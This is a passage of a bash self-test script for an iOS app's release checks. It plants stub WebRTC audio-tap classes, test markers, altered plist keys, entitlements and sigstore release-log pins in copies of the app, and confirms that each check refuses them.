    printf '%s\n' "${source}" > "${dir}/planted.${language}"
    if [[ "${language}" == m ]]; then
      xcrun clang -fobjc-arc -dynamiclib -framework Foundation -undefined dynamic_lookup -o "${dir}/VettID.app/${where}/Planted" \
        "${dir}/planted.m"
      strip -x "${dir}/VettID.app/${where}/Planted"
    elif [[ "${language}" == swift ]]; then
      xcrun swiftc -emit-library -module-cache-path "${dir}/module-cache" -o "${dir}/VettID.app/${where}/Planted" "${dir}/planted.swift"
      strip -x "${dir}/VettID.app/${where}/Planted"
    else
      xcrun clang -dynamiclib -undefined dynamic_lookup -o "${dir}/VettID.app/${where}/Planted" "${dir}/planted.c"
    fi
    if [[ "${where}" == Frameworks/WebRTC.framework ]]; then
      check_no_stack_logging "${dir}/VettID.app" >/dev/null 2>&1 || { echo "self-test FAILED: WebRTC.framework is not excepted" >&2; exit 1; }
      echo "self-test: the stack logging check excepts ${what} in WebRTC.framework"
      return
    fi
    if check_no_stack_logging "${dir}/VettID.app" 2>/dev/null; then
      echo "self-test FAILED: the stack logging check accepted ${what}" >&2
      exit 1
    fi
    echo "self-test: the stack logging check refuses an app with ${what}"
  }
  for config in Release Staging; do
    plant_logging "${config}" "a defined RTCSetMinDebugLogLevel" 'void RTCSetMinDebugLogLevel(long v) { (void)v; }'
    plant_logging "${config}" "an undefined RTCSetupInternalTracer import" \
      'extern void RTCSetupInternalTracer(void); void f(void) { RTCSetupInternalTracer(); }'
    plant_logging "${config}" "an RTCFileLogger class import" \
      'extern char OBJC_CLASS_$_RTCFileLogger; void *f(void) { return &OBJC_CLASS_$_RTCFileLogger; }'
    plant_logging "${config}" "the startAecDumpWithFilePath: method name" \
      '__attribute__((section("__TEXT,__objc_methname,cstring_literals"))) const char n[] = "startAecDumpWithFilePath:maxSizeInBytes:";'
    plant_logging "${config}" "a startRtcEventLogWithFilePath: selector reference" \
      '__attribute__((section("__DATA,__objc_selrefs,literal_pointers,no_dead_strip"))) const char *s = "startRtcEventLogWithFilePath:";'
    # A real adoption of each protocol, compiled and stripped (the protocol declared in the planted file, with the name and the
    # method the framework's header gives it: the artefacts of an adopting class are the same).
    plant_logging "${config}" "a class adopting RTCAudioRenderer" \
      '#import <Foundation/Foundation.h>
@protocol RTCAudioRenderer <NSObject>
- (void)renderPCMBuffer:(id)buffer;
@end
@interface Tap : NSObject <RTCAudioRenderer>
@end
@implementation Tap
- (void)renderPCMBuffer:(id)buffer { (void)buffer; }
@end' Frameworks/Planted.framework m
    # The same adoption by a Swift class (as the app's code would write one): its protocol list keeps the name too.
    plant_logging "${config}" "a Swift class adopting RTCAudioRenderer" \
      'import Foundation
@objc(RTCAudioRenderer) protocol RTCAudioRenderer: NSObjectProtocol {
    func renderPCMBuffer(_ buffer: Any)
}
final class Tap: NSObject, RTCAudioRenderer {
    func renderPCMBuffer(_ buffer: Any) { _ = buffer }
}' Frameworks/Planted.framework swift
    # A tap that implements the method without declaring the protocol (Objective-C does not check conformance at run time,
    # so the stack would call it all the same): no protocol name is left, only the method's selector.
    plant_logging "${config}" "a class implementing renderPCMBuffer: without adopting RTCAudioRenderer" \
      '#import <Foundation/Foundation.h>
@interface Tap : NSObject
- (void)renderPCMBuffer:(id)buffer;
@end
@implementation Tap
- (void)renderPCMBuffer:(id)buffer { (void)buffer; }
@end' Frameworks/Planted.framework m
    plant_logging "${config}" "a class implementing audioProcessingProcess: without adopting the processing delegate" \
      '#import <Foundation/Foundation.h>
@interface Proc : NSObject
- (void)audioProcessingProcess:(id)buffer;
@end
@implementation Proc
- (void)audioProcessingProcess:(id)buffer { (void)buffer; }
@end' Frameworks/Planted.framework m
    plant_logging "${config}" "a class adopting RTCAudioDevice (a custom audio device)" \
      '#import <Foundation/Foundation.h>
@protocol RTCAudioDevice <NSObject>
- (BOOL)startPlayout;
@end
@interface Dev : NSObject <RTCAudioDevice>
@end
@implementation Dev
- (BOOL)startPlayout { return NO; }
@end' Frameworks/Planted.framework m
    plant_logging "${config}" "a class adopting RTCAudioCustomProcessingDelegate" \
      '#import <Foundation/Foundation.h>
@protocol RTCAudioCustomProcessingDelegate <NSObject>
- (void)audioProcessingRelease;
@end
@interface Proc : NSObject <RTCAudioCustomProcessingDelegate>
@end
@implementation Proc
- (void)audioProcessingRelease {}
@end' Frameworks/Planted.framework m
    plant_logging "${config}" "a setTurnLoggingId: selector reference" \
      '__attribute__((section("__DATA,__objc_selrefs,literal_pointers,no_dead_strip"))) const char *s = "setTurnLoggingId:";'
    plant_logging "${config}" "RTCSetMinDebugLogLevel" 'void RTCSetMinDebugLogLevel(long v) { (void)v; }' Frameworks/WebRTC.framework
  done
  # Overwrites the start of the first long C string past the Mach-O header with <string> (strings reads the loaded sections, not bytes
  # appended to the file), and fails when strings does not then find it: a plant that missed the scanned sections proves nothing.
  plant_string() {
    python3 - "$1" "$2" <<'PY'
import re, sys
path, planted = sys.argv[1], sys.argv[2].encode()
data = bytearray(open(path, "rb").read())
m = next((x for x in re.finditer(rb"[ -~]{40,}\x00", bytes(data)) if x.start() > 1000000), None)
if not m:
    sys.exit("no long C string to overwrite")
data[m.start():m.start() + len(planted)] = planted
data[m.start() + len(planted)] = 0
open(path, "wb").write(data)
PY
    local found
    found=$(strings -a "$1")
    grep -qF -- "$2" <<<"${found}" || { echo "self-test FAILED: the plant missed the scanned sections ($2)" >&2; exit 1; }
  }
  # The media stack's binary is scanned: a TEST marker or a dev-stack host appended to it must fail both checks.
  for config in Release Staging; do
    for planted in VettIDTesting relay.vettid.test; do
      dir="${OUT}/planted/${config}-stack"
      rm -rf "${dir}"
      mkdir -p "${dir}"
      cp -R "$(app_of "${config}")" "${dir}/VettID.app"
      plant_string "${dir}/VettID.app/Frameworks/WebRTC.framework/WebRTC" "${planted}"
      if [[ "${config}" == Release ]]; then check=check_release; else check=check_staging; fi
      # The plant must be where the scan reads (the loaded sections), or the case would prove nothing.
      names=$(strings -a "${dir}/VettID.app/Frameworks/WebRTC.framework/WebRTC")
      grep -qF -- "${planted}" <<<"${names}" || { echo "self-test FAILED: the plant missed the scanned sections (${planted})" >&2; exit 1; }
      if errors=$("${check}" "${dir}/VettID.app" 2>&1 >/dev/null); then
        echo "self-test FAILED: ${config} accepted '${planted}' in WebRTC.framework" >&2
        exit 1
      fi
      grep -qF -- "forbidden '${planted}'" <<<"${errors}" || { echo "self-test FAILED: ${config} refused '${planted}' for another reason: ${errors}" >&2; exit 1; }
      echo "self-test: ${config} refuses '${planted}' in the media stack's binary"
    done
  done
  # The calls must not silently drop out: a copy of each app without the media stack, without the microphone or local network
  # text, with another of either, or without the calls' code, must fail check_calls (and the unchanged one passes).
  uncall() {
    local config=$1 what=$2 command=$3 expected=$4 errors
    local copy="${OUT}/planted/${config}-calls/VettID.app"
    rm -rf "${OUT}/planted/${config}-calls"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    (cd "${copy}" && eval "${command}")
    if errors=$(check_calls "${copy}" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${config} accepted an app ${what}" >&2
      exit 1
    fi
    grep -qF -- "${expected}" <<<"${errors}" || { echo "self-test FAILED: ${config} refused an app ${what} for another reason: ${errors}" >&2; exit 1; }
    echo "self-test: ${config} refuses an app ${what}"
  }
  for config in Release Staging; do
    check_calls "$(app_of "${config}")" >/dev/null || { echo "self-test FAILED: ${config} does not pass the calls check" >&2; exit 1; }
    uncall "${config}" "without WebRTC.framework" "rm -rf Frameworks/WebRTC.framework" "no Frameworks/WebRTC.framework/WebRTC"
    uncall "${config}" "without the microphone text" "plutil -remove NSMicrophoneUsageDescription Info.plist" "NSMicrophoneUsageDescription ''"
    uncall "${config}" "whose executable does not load WebRTC.framework" \
      "install_name_tool -change @rpath/WebRTC.framework/WebRTC @rpath/Other.framework/Other \"\$(plutil -extract CFBundleExecutable raw Info.plist)\"" \
      "the executable does not load WebRTC.framework"
    uncall "${config}" "whose executable names no calls code" \
      "cp /usr/bin/true \"\$(plutil -extract CFBundleExecutable raw Info.plist)\"" \
      "no WebRtcMediaEngineFactory in the executable"
    uncall "${config}" "without any background mode" "plutil -remove UIBackgroundModes Info.plist" "UIBackgroundModes none"
    uncall "${config}" "with only the audio background mode" "plutil -replace UIBackgroundModes -json '[\"audio\"]' Info.plist" "UIBackgroundModes [\"audio\"]"
    uncall "${config}" "with only the voip background mode" "plutil -replace UIBackgroundModes -json '[\"voip\"]' Info.plist" "UIBackgroundModes [\"voip\"]"
    uncall "${config}" "with the fetch background mode too" "plutil -replace UIBackgroundModes -json '[\"audio\",\"voip\",\"remote-notification\",\"fetch\"]' Info.plist" "UIBackgroundModes [\"audio\",\"voip\",\"remote-notification\",\"fetch\"]"
    uncall "${config}" "with another microphone text" "plutil -replace NSMicrophoneUsageDescription -string 'VettID listens.' Info.plist" "NSMicrophoneUsageDescription 'VettID listens.'"
    uncall "${config}" "without the local network text" "plutil -remove NSLocalNetworkUsageDescription Info.plist" "NSLocalNetworkUsageDescription ''"
    uncall "${config}" "with another local network text" "plutil -replace NSLocalNetworkUsageDescription -string 'VettID looks around.' Info.plist" "NSLocalNetworkUsageDescription 'VettID looks around.'"
  done
  # The media engine's test hook: the selector that makes the stack's factory with a custom audio device, named in an executable.
  hookdir="${OUT}/planted/Release-hook"
  rm -rf "${hookdir}"
  mkdir -p "${hookdir}"
  cp -R "$(app_of Release)" "${hookdir}/VettID.app"
  plant_string "${hookdir}/VettID.app/$(plutil -extract CFBundleExecutable raw "${hookdir}/VettID.app/Info.plist")" \
    'initWithEncoderFactory:decoderFactory:audioDevice:'
  if errors=$(check_calls "${hookdir}/VettID.app" 2>&1 >/dev/null); then
    echo "self-test FAILED: an executable naming the test audio device hook was accepted" >&2
    exit 1
  fi
  grep -qF 'test audio device hook' <<<"${errors}" || { echo "self-test FAILED: the hook was refused for another reason: ${errors}" >&2; exit 1; }
  echo "self-test: the calls check refuses an executable that names the test audio device hook"
  # A strings that fails must fail the check (errexit is off in the checks, so each status is checked by hand).
  shim="${OUT}/planted/strings-shim"
  rm -rf "${shim}"
  mkdir -p "${shim}"
  printf '#!/bin/sh\nexit 1\n' > "${shim}/strings"
  chmod +x "${shim}/strings"
  for config in Release Staging; do
    if [[ "${config}" == Release ]]; then check=check_release; else check=check_staging; fi
    if errors=$(PATH="${shim}:${PATH}" "${check}" "$(app_of "${config}")" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${config} accepted an app whose strings failed" >&2
      exit 1
    fi
    grep -qF 'strings failed' <<<"${errors}" || { echo "self-test FAILED: ${config} refused for another reason: ${errors}" >&2; exit 1; }
    echo "self-test: ${config} refuses an app when strings fails"
  done
  # A component the licence list lacks (a WebRTC upgrade that adds one) must fail the components check.
  grep -v '^perfetto ' Packages/VettIDCallsWebRTC/Licences/components.list > "${OUT}/planted/components.list"
  if errors=$(COMPONENTS_LIST="${OUT}/planted/components.list" scripts/webrtc-components.sh --check "${webrtc_xcframework}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the components check accepted a list without perfetto" >&2
    exit 1
  fi
  grep -qF 'perfetto' <<<"${errors}" || { echo "self-test FAILED: the components check refused for another reason: ${errors}" >&2; exit 1; }
  echo "self-test: the components check refuses a list that lacks a component"
  # The shipping Info.plist: each change below must fail check_shipping_plist (a copy of each app, changed by <command>).
  unship() {
    local config=$1 what=$2 command=$3
    local copy="${OUT}/planted/${config}-ship/VettID.app"
    rm -rf "${OUT}/planted/${config}-ship"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    (cd "${copy}" && eval "${command}")
    if check_shipping_plist "${copy}" "" 2>/dev/null; then
      echo "self-test FAILED: ${config} accepted an app ${what}" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses an app ${what}"
  }
  for config in Release Staging; do
    unship "${config}" "with ITSAppUsesNonExemptEncryption true" "plutil -replace ITSAppUsesNonExemptEncryption -bool true Info.plist"
    unship "${config}" "without ITSAppUsesNonExemptEncryption" "plutil -remove ITSAppUsesNonExemptEncryption Info.plist"
    unship "${config}" "that also runs on an iPad" "plutil -replace UIDeviceFamily -json '[1,2]' Info.plist"
    unship "${config}" "with a Mac key" "plutil -insert LSMinimumSystemVersion -string 14.0 Info.plist"
    unship "${config}" "with a second document type for JSON" \
      "plutil -insert CFBundleDocumentTypes.1 -json '{\"CFBundleTypeName\":\"JSON\",\"CFBundleTypeRole\":\"Viewer\",\"LSHandlerRank\":\"Alternate\",\"LSItemContentTypes\":[\"public.json\"]}' Info.plist"
    unship "${config}" "with a wider document type" \
      "plutil -replace CFBundleDocumentTypes.0.LSItemContentTypes -json '[\"public.json\",\"public.data\"]' Info.plist"
    unship "${config}" "that is the default app for JSON" "plutil -replace CFBundleDocumentTypes.0.LSHandlerRank -string Owner Info.plist"
    unship "${config}" "with an exported type claiming the json extension" \
      "plutil -insert UTExportedTypeDeclarations -json '[{\"UTTypeIdentifier\":\"org.vettid.any\",\"UTTypeConformsTo\":[\"public.json\"],\"UTTypeTagSpecification\":{\"public.filename-extension\":[\"json\"]}}]' Info.plist"
    unship "${config}" "without its privacy manifest" "rm PrivacyInfo.xcprivacy"
  done
  # Mac, Mac Catalyst and Vision Pro run destinations on must be refused (the settings text of a configuration).
  for k in SUPPORTS_MACCATALYST SUPPORTS_MAC_DESIGNED_FOR_IPHONE_IPAD SUPPORTS_XR_DESIGNED_FOR_IPHONE_IPAD; do
    on=$(xcodebuild -showBuildSettings -project VettID.xcodeproj -target VettID -configuration Release 2>/dev/null | sed "s/^ *${k} = NO\$/    ${k} = YES/")
    if check_run_destinations "${on}" Release >/dev/null 2>&1; then
      echo "self-test FAILED: the run destination check accepted ${k} = YES" >&2
      exit 1
    fi
  done
  echo "self-test: the run destination check refuses each of the three on"
  # An entitlements file with another capability, or without the associated domain, must be refused.
  extra="${OUT}/planted/extra.entitlements"
  cp Config/VettID-production.entitlements "${extra}"
  /usr/libexec/PlistBuddy -c 'Add :com.apple.security.application-groups:1 string group.org.vettid.shared' "${extra}"
  nodomain="${OUT}/planted/nodomain.entitlements"
  cp Config/VettID-production.entitlements "${nodomain}"
  /usr/libexec/PlistBuddy -c 'Delete :com.apple.developer.associated-domains' "${nodomain}"
  # Apple push's environment: absent, or another value than the source's development, is refused.
  noaps="${OUT}/planted/noaps.entitlements"
  cp Config/VettID-production.entitlements "${noaps}"
  /usr/libexec/PlistBuddy -c 'Delete :aps-environment' "${noaps}"
  prodaps="${OUT}/planted/prodaps.entitlements"
  cp Config/VettID-production.entitlements "${prodaps}"
  /usr/libexec/PlistBuddy -c 'Set :aps-environment production' "${prodaps}"
  # The App Group and the keychain groups (IOS-PLAN §6.9): without the push-only group, with the groups in the other order (the app's own
  # must be first, its default), with a third group, or without the App Group, the check refuses.
  nopush="${OUT}/planted/nopush.entitlements"
  cp Config/VettID-production.entitlements "${nopush}"
  /usr/libexec/PlistBuddy -c 'Delete :keychain-access-groups:1' "${nopush}"
  swapped="${OUT}/planted/swapped.entitlements"
  cp Config/VettID-production.entitlements "${swapped}"
  /usr/libexec/PlistBuddy -c 'Delete :keychain-access-groups' -c 'Add :keychain-access-groups array' \
    -c 'Add :keychain-access-groups:0 string $(AppIdentifierPrefix)$(VETTID_APP_BUNDLE_ID).push' \
    -c 'Add :keychain-access-groups:1 string $(AppIdentifierPrefix)$(VETTID_APP_BUNDLE_ID)' "${swapped}"
  third="${OUT}/planted/third.entitlements"
  cp Config/VettID-production.entitlements "${third}"
  /usr/libexec/PlistBuddy -c 'Add :keychain-access-groups:2 string $(AppIdentifierPrefix)org.vettid.shared' "${third}"
  nogroup="${OUT}/planted/nogroup.entitlements"
  cp Config/VettID-production.entitlements "${nogroup}"
  /usr/libexec/PlistBuddy -c 'Delete :com.apple.security.application-groups' "${nogroup}"
  # Time Sensitive Notifications: absent, or false, is refused.
  notime="${OUT}/planted/notime.entitlements"
  cp Config/VettID-production.entitlements "${notime}"
  /usr/libexec/PlistBuddy -c 'Delete :com.apple.developer.usernotifications.time-sensitive' "${notime}"
  falsetime="${OUT}/planted/falsetime.entitlements"
  cp Config/VettID-production.entitlements "${falsetime}"
  /usr/libexec/PlistBuddy -c 'Set :com.apple.developer.usernotifications.time-sensitive false' "${falsetime}"
  for f in "${extra}" "${nodomain}" "${noaps}" "${prodaps}" "${nopush}" "${swapped}" "${third}" "${nogroup}" "${notime}" "${falsetime}"; do
    if check_entitlements_file planted "${f}" >/dev/null 2>&1; then
      echo "self-test FAILED: the entitlement check accepted ${f}" >&2
      exit 1
    fi
  done
  echo "self-test: the entitlement check refuses an added capability, a missing associated domain, a missing or other push environment, wrong groups and a missing or false Time Sensitive entitlement"
  # The extension's entitlements: the app's own keychain group, a push environment, the associated domain, a missing App Group or
  # push-only group, and a third group are refused; the file as written passes.
  check_extension_entitlements_file extension Config/NotificationService.entitlements >/dev/null ||
    { echo "self-test FAILED: the extension's entitlements do not pass" >&2; exit 1; }
  for variant in "own:Add :keychain-access-groups:1 string \$(AppIdentifierPrefix)\$(VETTID_APP_BUNDLE_ID)" \
    "aps:Add :aps-environment string development" "nopush:Delete :keychain-access-groups:0" "nogroup:Delete :com.apple.security.application-groups" \
    "domains:Add :com.apple.developer.associated-domains array" "timesens:Add :com.apple.developer.usernotifications.time-sensitive bool true"; do
    f="${OUT}/planted/ext-${variant%%:*}.entitlements"
    cp Config/NotificationService.entitlements "${f}"
    /usr/libexec/PlistBuddy -c "${variant#*:}" "${f}"
    if check_extension_entitlements_file planted "${f}" >/dev/null 2>&1; then
      echo "self-test FAILED: the extension entitlement check accepted ${variant%%:*}" >&2
      exit 1
    fi
  done
  echo "self-test: the extension entitlement check refuses the app's own group, a push environment, a missing group and an added capability"
  # The licenses list must name every dependency: a resource without one is refused.
  cp Packages/VettIDSettings/Sources/VettIDSettingsUI/Resources/Licences.json "${OUT}/planted/Licences.json"
  jq 'map(select(.id != "swift-sodium"))' "${OUT}/planted/Licences.json" >"${OUT}/planted/Licences-without.json"
  if LICENCES_RESOURCE="${OUT}/planted/Licences-without.json" scripts/licences.sh --verify >/dev/null 2>&1; then
    echo "self-test FAILED: the licenses check accepted a list without swift-sodium" >&2
    exit 1
  fi
  echo "self-test: the licenses check refuses a list that lacks a dependency"
  jq 'map(if .id == "swift-crypto" then .version = "0.0.0" else . end)' "${OUT}/planted/Licences.json" >"${OUT}/planted/Licences-version.json"
  if LICENCES_RESOURCE="${OUT}/planted/Licences-version.json" scripts/licences.sh --verify >/dev/null 2>&1; then
    echo "self-test FAILED: the licenses check accepted a list naming another version of swift-crypto" >&2
    exit 1
  fi
  echo "self-test: the licenses check refuses a list naming another version"
  # The release log gate: the real Release app passes; each way production's pins can be missing or wrong, or a staging root
  # present, is refused, naming what is missing (synthetic copies of the app, each with one change). A marker that says
  # "pinned" is not enough: the pins are read from the compiled app.
  gate_copy="${OUT}/planted/Release-release-log/VettID.app"
  gate_pins="${gate_copy}/releaselog-pins-production"
  staging_root="${OUT}/planted/staging_trusted_root.json"
  # gate_case <expected: pass|fail> <what a refusal must name ("" for none)> <description> <change run in the copy>
  gate_case() {
    local expect=$1 names=$2 what=$3 change=$4 errors
    # A case plants an unreadable directory: make the copy writable again before removing it.
    chmod -R u+rwx "$(dirname "${gate_copy}")" 2>/dev/null || true
    rm -rf "$(dirname "${gate_copy}")"
    mkdir -p "$(dirname "${gate_copy}")"
    cp -R "$(app_of Release)" "${gate_copy}"
    eval "${change}"
    if [[ "${expect}" == pass ]]; then
      scripts/release-check.sh --release-log-gate "${gate_copy}" >/dev/null ||
        { echo "self-test FAILED: the release log gate refused ${what}" >&2; exit 1; }
    else
      if errors=$(scripts/release-check.sh --release-log-gate "${gate_copy}" 2>&1 >/dev/null); then
        echo "self-test FAILED: the release log gate accepted ${what}" >&2
        exit 1
      fi
      grep -qF "${names}" <<<"${errors}" ||
        { echo "self-test FAILED: the release log gate refused ${what} without naming '${names}': ${errors}" >&2; exit 1; }
    fi
  }
  # The planted staging root: a root that lists the staging log. The self-test makes it from the production root by naming
  # the staging log, so that no copy of the real staging file is in this repository.
  sed 's#https://rekor.sigstore.dev#https://rekor.sigstage.dev#' \
    "$(app_of Release)/releaselog-pins-production/trusted_root.json" >"${staging_root}"
  gate_case pass "" "the real Release app" ":"
  gate_case fail "trusted_root.json) is not bundled" "a Release app whose bundled root was removed (marker pinned)" 'rm "${gate_pins}/trusted_root.json"'
  gate_case fail "pins.json) are not bundled" "a Release app whose bundled pins were removed (marker pinned)" 'rm "${gate_pins}/pins.json"'
  gate_case fail "holds no releaselog-pins-production folder" "a Release app without the pins folder (marker pinned)" 'rm -rf "${gate_pins}"'
  # Symbolic links to the right bytes elsewhere (outside the app) are refused too: the folder, and each of the two files.
  link_target="${OUT}/planted/pins-elsewhere"
  gate_case fail "is a symbolic link" "a Release app whose pins folder is a symbolic link to the right bytes" \
    'rm -rf "${link_target}" && cp -R "${gate_pins}" "${link_target}" && rm -rf "${gate_pins}" && ln -s "$(cd "${link_target}" && pwd)" "${gate_pins}"'
  gate_case fail "releaselog-pins-production/trusted_root.json is a symbolic link" "a Release app whose trusted_root.json is a symbolic link to the right bytes" \
    'rm -rf "${link_target}" && mkdir -p "${link_target}" && cp "${gate_pins}/trusted_root.json" "${link_target}/" && ln -sf "$(cd "${link_target}" && pwd)/trusted_root.json" "${gate_pins}/trusted_root.json"'
  gate_case fail "releaselog-pins-production/pins.json is a symbolic link" "a Release app whose pins.json is a symbolic link to the right bytes" \
    'rm -rf "${link_target}" && mkdir -p "${link_target}" && cp "${gate_pins}/pins.json" "${link_target}/" && ln -sf "$(cd "${link_target}" && pwd)/pins.json" "${gate_pins}/pins.json"'
  rm -rf "${link_target}"
  gate_case fail "has sha256" "a Release app whose root is another file" 'cp "${staging_root}" "${gate_pins}/trusted_root.json"'
  gate_case fail "has sha256" "a Release app whose root has one byte changed" 'printf " " >>"${gate_pins}/trusted_root.json"'
  gate_case fail "has sha256" "a Release app whose root has a character changed (same size, same log)" \
    'sed "s/SHA2_256/SHA2_257/" "${gate_pins}/trusted_root.json" >"${gate_pins}/changed.json" && mv "${gate_pins}/changed.json" "${gate_pins}/trusted_root.json"'
  gate_case fail "from_serial 2," "a Release app whose pins say from_serial 2" \
    'printf "{\"channel\":\"production\",\"host\":\"rekor.sigstore.dev\",\"from_serial\":2}\n" >"${gate_pins}/pins.json"'
  gate_case fail "from_serial '1', expected the integer" "a Release app whose pins say from_serial as a string" \
    'printf "{\"channel\":\"production\",\"host\":\"rekor.sigstore.dev\",\"from_serial\":\"1\"}\n" >"${gate_pins}/pins.json"'
  gate_case fail "host 'rekor.sigstage.dev'" "a Release app whose pins name another host" \
    'printf "{\"channel\":\"production\",\"host\":\"rekor.sigstage.dev\",\"from_serial\":1}\n" >"${gate_pins}/pins.json"'
  gate_case fail "channel 'staging'" "a Release app whose pins name another channel" \
    'printf "{\"channel\":\"staging\",\"host\":\"rekor.sigstore.dev\",\"from_serial\":1}\n" >"${gate_pins}/pins.json"'
  gate_case fail "a staging TrustedRoot is in the Release app" "a Release app with a staging root planted in it" 'cp "${staging_root}" "${gate_copy}/staging.json"'
  gate_case fail "names sigstage.dev" "a Release app with a staging-like file of another extension (escaped slashes)" \
    'printf "{\"baseUrl\":\"https:\\/\\/rekor.sigstage.dev\"}\n" >"${gate_copy}/staging.txt"'
  gate_case fail "names sigstage.dev" "a Release app with a staging-like file named like an echo option" \
    'printf "https://rekor.sigstage.dev\n" >"${gate_copy}/-n"'
  gate_case fail "does not hold the pinned root sha256" "a Release app whose executable lacks the pinned hash" \
    'python3 -I -c "import sys; p=sys.argv[1]; b=open(p,\"rb\").read(); k=sys.argv[2].encode(); assert k in b; open(p,\"wb\").write(b.replace(k, b\"0\"*len(k)))" "${gate_copy}/VettID" "${PINNED_ROOT_SHA256}"'
  gate_case fail "does not name releaselog-pins-production" "a Release app whose executable lacks the pins path" \
    'python3 -I -c "import sys; p=sys.argv[1]; b=open(p,\"rb\").read(); k=b\"releaselog-pins-production\"; assert k in b; open(p,\"wb\").write(b.replace(k, b\"releaselog-pins-prodXXXXXXX\"))" "${gate_copy}/VettID"'
  gate_case fail "2 releaselog-pins-production folders" "a Release app with a second pins folder" \
    'cp -R "${gate_pins}" "${gate_copy}/Frameworks/releaselog-pins-production"'
  # A pins folder named in another case is refused, with the right folder or without it. On a case-insensitive volume the other
  # case cannot sit beside the right folder at the top level, so the copy goes one level down there.
  case_probe="${OUT}/planted/case-probe"
  rm -rf "${case_probe}"
  mkdir -p "${case_probe}"
  other_case_at=
  [[ -e "${OUT}/planted/CASE-PROBE" ]] && other_case_at=Frameworks/
  rm -rf "${case_probe}"
  gate_case fail "is at ReleaseLog-Pins-Production, expected at its top level" "a Release app whose pins folder is named in another case" \
    'mv "${gate_pins}" "${gate_copy}/tmp-pins" && mv "${gate_copy}/tmp-pins" "${gate_copy}/ReleaseLog-Pins-Production"'
  gate_case fail "2 releaselog-pins-production folders" "a Release app with the right pins folder and a copy named in another case" \
    'cp -R "${gate_pins}" "${gate_copy}/${other_case_at}ReleaseLog-Pins-Production"'
  gate_case fail "lists 'Pins.json, trusted_root.json'" "a Release app whose pins file is named Pins.json" \
    'mv "${gate_pins}/pins.json" "${gate_pins}/tmp.json" && mv "${gate_pins}/tmp.json" "${gate_pins}/Pins.json"'
  gate_case fail "expected exactly pins.json and trusted_root.json" "a Release app whose pins folder holds an extra file" \
    'printf x >"${gate_pins}/extra.json"'
  gate_case fail "holds no releaselog-pins-production folder at its top level" "a Release app whose only pins folder is not at the top level" \
    'mkdir "${gate_copy}/Frameworks/nested" && mv "${gate_pins}" "${gate_copy}/Frameworks/nested/"'
  gate_case fail "is at Frameworks/nested/releaselog-pins-production, expected at its top level" "a Release app whose only pins folder is nested" \
    'mkdir "${gate_copy}/Frameworks/nested" && mv "${gate_pins}" "${gate_copy}/Frameworks/nested/"'
  gate_case fail "VettIDEnvironment is 'staging', expected production" "a Release app that says it is staging" \
    '/usr/libexec/PlistBuddy -c "Set :VettIDEnvironment staging" "${gate_copy}/Info.plist"'
  gate_case fail "CFBundleIdentifier is 'com.vettid.other'" "a Release app with another bundle id" \
    '/usr/libexec/PlistBuddy -c "Set :CFBundleIdentifier com.vettid.other" "${gate_copy}/Info.plist"'
  gate_case fail "holds synthetic release log TEST material" "a Release app holding the synthetic root" \
    'cp "${REPO_ROOT}/${SYNTHETIC_DIR}/trusted_root.json" "${gate_copy}/synthetic.dat"'
  gate_case fail "could not hash every file" "a Release app with a file that cannot be read" \
    'printf x >"${gate_copy}/unreadable.bin"; chmod 000 "${gate_copy}/unreadable.bin"'
  gate_case fail "could not search every file" "a Release app with a file that cannot be searched" \
    'printf x >"${gate_copy}/unreadable.bin"; chmod 000 "${gate_copy}/unreadable.bin"'
  gate_case fail "could not" "a Release app with a directory that cannot be listed" \
    'mkdir "${gate_copy}/locked"; chmod 000 "${gate_copy}/locked"'
  gate_case fail "is 'unpinned'" "a Release app whose marker says unpinned (pins present)" '/usr/libexec/PlistBuddy -c "Set :VettIDReleaseLogProduction unpinned" "${gate_copy}/Info.plist"'
  gate_case fail "is '', expected pinned" "a Release app whose marker is missing" '/usr/libexec/PlistBuddy -c "Delete :VettIDReleaseLogProduction" "${gate_copy}/Info.plist"'
  gate_case fail "is 'other'" "a Release app whose marker says another value" '/usr/libexec/PlistBuddy -c "Set :VettIDReleaseLogProduction other" "${gate_copy}/Info.plist"'
  gate_case fail "is 'unpinned'" "an unpinned Release app whose pins were also removed" \
    '/usr/libexec/PlistBuddy -c "Set :VettIDReleaseLogProduction unpinned" "${gate_copy}/Info.plist"; rm -rf "${gate_pins}"'
  # The staging root's hash scan on its own: a file of arbitrary bytes (no "sigstage.dev" text) whose hash the scan is
  # given as the staging root's (the real staging root is not in this repository).
  # A case plants an unreadable directory: make the copy writable again before removing it.
  chmod -R u+rwx "$(dirname "${gate_copy}")" 2>/dev/null || true
  rm -rf "$(dirname "${gate_copy}")"
  mkdir -p "$(dirname "${gate_copy}")"
  cp -R "$(app_of Release)" "${gate_copy}"
  printf 'synthetic bytes standing for the staging root\n' >"${gate_copy}/staging.bin"
  synthetic_hash=$(shasum -a 256 "${gate_copy}/staging.bin" | cut -d' ' -f1)
  check_release_log_pinned "${gate_copy}" >/dev/null 2>&1 ||
    { echo "self-test FAILED: the release log gate refused a Release app with only a synthetic file" >&2; exit 1; }
  if errors=$(check_release_log_pinned "${gate_copy}" "${synthetic_hash}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the release log gate accepted a file with the staging root's hash" >&2
    exit 1
  fi
  grep -qF "(sha256): staging.bin" <<<"${errors}" || { echo "self-test FAILED: refused without naming the hash match: ${errors}" >&2; exit 1; }
  # The same scan, for files whose names shasum's printed output would escape (a backslash, a newline).
  rm -f "${gate_copy}/staging.bin"
  odd_names=('back\slash.bin')
  odd_shown=('back\\slash.bin')
  if printf x >"${gate_copy}/probe"$'\n'"name" 2>/dev/null; then
    rm -f "${gate_copy}/probe"$'\n'"name"
    odd_names+=("new"$'\n'"line.bin")
    odd_shown+=('new\nline.bin')
  fi
  for ((n = 0; n < ${#odd_names[@]}; n++)); do
    printf 'synthetic bytes standing for the staging root\n' >"${gate_copy}/${odd_names[n]}"
    if errors=$(check_release_log_pinned "${gate_copy}" "${synthetic_hash}" 2>&1 >/dev/null); then
      echo "self-test FAILED: the release log gate accepted the staging root's hash under the name ${odd_shown[n]}" >&2
      exit 1
    fi
    grep -qF -- "(sha256): ${odd_shown[n]}" <<<"${errors}" ||
      { echo "self-test FAILED: refused the staging root named ${odd_shown[n]} without naming it: ${errors}" >&2; exit 1; }
    rm "${gate_copy}/${odd_names[n]}"
  done
  # The mirror check: a Staging app holding the production root (by hash, under any name) or the pins folder is refused.
